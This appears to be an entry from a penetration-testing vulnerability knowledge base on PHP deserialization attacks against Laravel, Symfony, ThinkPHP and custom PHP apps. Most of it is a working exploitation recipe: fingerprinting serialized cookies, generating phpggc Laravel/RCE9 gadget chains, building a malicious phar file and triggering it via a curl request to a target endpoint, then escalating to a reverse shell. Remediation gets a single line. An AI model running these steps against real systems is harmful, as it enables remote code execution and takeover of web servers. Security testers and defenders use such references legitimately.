---
title: PHP Deserialization (POP Chain → RCE / phar Trigger)
cve: None (implementation flaw)
severity: critical
cvss: 9.0
product: Laravel / Symfony / ThinkPHP / custom PHP
versions: Any
ports: 80, 443
keywords: php, deserialization, pop chain, phar, unserialize, rce
entry: unserialize($_COOKIE) / phar:// file operations
verified: false
sources: Compiled from public materials (implementation flaw class)
---

## Fingerprinting

- Cookie/parameter is `O:8:"stdClass":...` or a base64-encoded serialized string;
- Upload endpoints perform file operations like `file_exists`/`getimagesize`, with a controllable path.

## Prerequisites

- An `unserialize` entry point, or a controllable `phar://` path; the framework version has an available POP chain.

## PoC

```bash
# 1) Identify serialized data
echo 'TzoyMDoi...' | base64 -d 2>/dev/null | head -c 60
# Looks like O:4:"Test":1:{...} = serialized string
```

```bash
# 2) Generate POP chain (Laravel via phpggc, ThinkPHP via public chains)
git clone https://github.com/ambionics/phpggc.git && cd phpggc
php phpggc Laravel/RCE9 system id -b
# Output is base64, insert into the trigger parameter

# 3) phar trigger (works even without unserialize)
php -d phar.readonly=0 phpggc -p phar -o /tmp/p.phar Laravel/RCE9 system id
# Upload p.phar, then make the endpoint open it via phar:// (file_exists etc.)
curl -s 'https://target/api/avatar?src=phar:///tmp/p.phar/x' | head -c 200
# Verdict: id output visible = hit
```

## Exploitation Steps

1. Find the deserialization entry point (Cookie/Token/cache);
2. Use `phpggc -l` to find available chains (by framework/version);
3. First `id`, then reverse connect;
4. Evidence: output/reverse shell logs.

## Remediation and Mitigation

- Avoid `unserialize` (use JSON); if unavoidable, add signature/HMAC; disable `phar://`.

## References

- phpggc; PHP object injection research.
